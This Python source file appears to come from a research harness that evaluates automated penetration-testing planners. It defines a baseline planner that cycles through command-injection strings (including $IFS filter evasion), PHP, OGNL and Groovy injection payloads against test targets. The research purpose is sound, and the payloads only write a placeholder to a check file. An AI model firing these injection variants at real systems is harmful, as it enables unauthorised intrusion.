"""Deterministic heuristic planner.

This planner is not the thesis contribution.  It exists for three practical
reasons:

1. It lets the oracle, harness, and ground-truth machinery be tested without an
   API key.
2. It provides a transparent lower bound for the LLM planner.
3. It exercises the same ``{CMD}``/``{GT_PATH}`` contract as the LLM planner.

The payload variants are deliberately simple shell/expression mutations.  They
are not a substitute for a real exploitation agent.
"""

from __future__ import annotations

from veripen.agents.base import BasePlanner
from veripen.core.schemas import ExploitClaim, Feedback, TargetSpec, Verdict, VulnerabilityType


def command_variants(target: TargetSpec) -> list[str]:
    base = target.payload_template
    variants = [
        base,
        "; echo {CMD} > {GT_PATH}; cat {GT_PATH}",
        "| echo {CMD} > {GT_PATH}; cat {GT_PATH}",
        "&& echo {CMD} > {GT_PATH}; cat {GT_PATH}",
        "; echo$IFS{CMD}>$IFS{GT_PATH};cat$IFS{GT_PATH}",
        '; echo "{CMD}" > {GT_PATH}; cat {GT_PATH}',
        "$(echo {CMD} > {GT_PATH}; cat {GT_PATH})",
        "`echo {CMD} > {GT_PATH}; cat {GT_PATH}`",
        "; (echo {CMD} > {GT_PATH}); cat {GT_PATH}",
        "; printf '%s' {CMD} > {GT_PATH}; cat {GT_PATH}",
    ]
    return list(dict.fromkeys(variants))


def php_variants() -> list[str]:
    return [
        "<?php echo {CMD}; ?>",
        "<?php file_put_contents('{GT_PATH}', {CMD}); echo {CMD}; ?>",
        "<?php print({CMD}); ?>",
        "<?php echo strval({CMD}); ?>",
        "<?php $x = {CMD}; echo $x; ?>",
        "<?php file_put_contents('{GT_PATH}', strval({CMD})); print({CMD}); ?>",
    ]


def ognl_variants() -> list[str]:
    return [
        "%{{CMD}}",
        "%24{{CMD}}",
        "${{CMD}}",
        "%{{CMD} + 0}",
        "%{{CMD}.toString()}",
    ]


def groovy_variants() -> list[str]:
    return [
        '{"script":"{CMD}"}',
        '{"script":{"inline":"{CMD}"}}',
        '{"script":"def x = {CMD}; return x"}',
    ]


class HeuristicPlanner(BasePlanner):
    name = "HeuristicPlanner"

    def __init__(self, target: TargetSpec) -> None:
        super().__init__(target)
        self.variants = self._build_variants()
        self.index = 0
        self.last_verdict: Verdict | None = None

    def _build_variants(self) -> list[str]:
        vt = self.target.vulnerability_type
        if vt in {VulnerabilityType.COMMAND_INJECTION, VulnerabilityType.MOCK}:
            if self.target.metadata.get("command_slot") and self.target.metadata.get(
                "command_slot_template"
            ):
                slot = str(self.target.metadata["command_slot_template"])
                wrappers = [
                    "echo {CMD} > {GT_PATH}; cat {GT_PATH}",
                    "echo$IFS{CMD}>$IFS{GT_PATH};cat$IFS{GT_PATH}",
                    'echo "{CMD}" > {GT_PATH}; cat {GT_PATH}',
                    "printf '%s' {CMD} > {GT_PATH}; cat {GT_PATH}",
                    "(echo {CMD} > {GT_PATH}); cat {GT_PATH}",
                ]
                variants = [self.target.payload_template] + [
                    slot.replace("{CMD}", wrapper) for wrapper in wrappers
                ]
                return list(dict.fromkeys(variants))
            return command_variants(self.target)
        if vt == VulnerabilityType.PHP_CGI_ARG_INJECTION:
            return list(dict.fromkeys([self.target.payload_template, *php_variants()]))
        if vt == VulnerabilityType.OGNL_INJECTION:
            return list(dict.fromkeys([self.target.payload_template, *ognl_variants()]))
        if vt == VulnerabilityType.GROOVY_INJECTION:
            return list(dict.fromkeys([self.target.payload_template, *groovy_variants()]))
        return [self.target.payload_template]

    def propose(self) -> ExploitClaim:
        payload = self.variants[self.index % len(self.variants)]
        # Advance only after a rejection; a successful run is stopped by the
        # harness, and an error consumes one variant before retrying.
        rationale = (
            f"heuristic variant {self.index + 1}/{len(self.variants)} for "
            f"{self.target.vulnerability_type.value}"
        )
        claim = self.target.make_claim(payload, rationale=rationale)
        self.history.append({"claim": claim.model_dump(), "feedback": None})
        return claim

    def update(self, feedback: Feedback | str) -> None:
        super().update(feedback)
        if isinstance(feedback, Feedback):
            self.last_verdict = Verdict(feedback.status) if feedback.status in Verdict._value2member_map_ else None
            if self.last_verdict == Verdict.VERIFIED:
                return
        self.index += 1

    def reset(self) -> None:
        super().reset()
        self.index = 0
        self.last_verdict = None
